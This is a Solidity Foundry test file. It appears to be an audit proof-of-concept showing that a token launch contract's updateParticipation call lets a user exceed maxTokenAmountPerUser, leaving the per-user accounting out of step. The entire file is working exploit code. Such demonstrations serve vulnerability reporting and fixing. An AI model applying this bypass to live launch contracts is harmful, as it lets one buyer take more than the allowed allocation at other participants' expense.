// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_259_L08_r1 is ExhibitHarness {
    function _sign(bytes memory encoded) private view returns (bytes memory) {
        bytes32 structHash = keccak256(encoded);
        bytes32 messageHash = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(admin.privateKey, messageHash);
        return abi.encodePacked(r, s, v);
    }

    function _createGroup() private {
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 5e17, isEnabled: true});

        vm.startPrank(manager);
        launch.createLaunchGroup(testLaunchGroupId, address(currency), cfg, settings);
        vm.stopPrank();
    }

    function _participate(address user, bytes32 partId, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: testUserId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _sign(abi.encode(req));
        uint256 currencyAmount = _getCurrencyAmount(testLaunchGroupId, address(currency), tokenAmount);

        vm.startPrank(user);
        currency.approve(address(launch), currencyAmount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update(address user, bytes32 prevId, bytes32 newId, uint256 tokenAmount)
        private
        returns (bool ok)
    {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: testUserId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _sign(abi.encode(req));

        ParticipationInfo memory prev = launch.getParticipationInfo(prevId);
        uint256 newCurrencyAmount = _getCurrencyAmount(testLaunchGroupId, address(currency), tokenAmount);
        uint256 additional = newCurrencyAmount - prev.currencyAmount;

        vm.startPrank(user);
        currency.approve(address(launch), additional);
        vm.stopPrank();

        vm.prank(user);
        ok = _bypass(
            "updateParticipation exceeds maxTokenAmountPerUser",
            address(launch),
            abi.encodeCall(Launch.updateParticipation, (req, sig))
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        uint256 unit = 10 ** launch.tokenDecimals();
        vm.prank(user1);
        currency.transfer(attacker, 1500 * unit);

        _createGroup();

        bytes32 prevId = bytes32(uint256(1));
        bytes32 newId = bytes32(uint256(2));
        _participate(attacker, prevId, 1000 * unit);

        bool ok = _update(attacker, prevId, newId, 3000 * unit + 1);
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(newId);
        LaunchGroupSettings memory settings = launch.getLaunchGroupSettings(testLaunchGroupId);

        assertGt(info.tokenAmount, settings.maxTokenAmountPerUser, "max limit not bypassed");
        assertLt(
            launch.getUserTokensByLaunchGroup(testLaunchGroupId, testUserId),
            info.tokenAmount,
            "accounting mismatch"
        );
    }
}
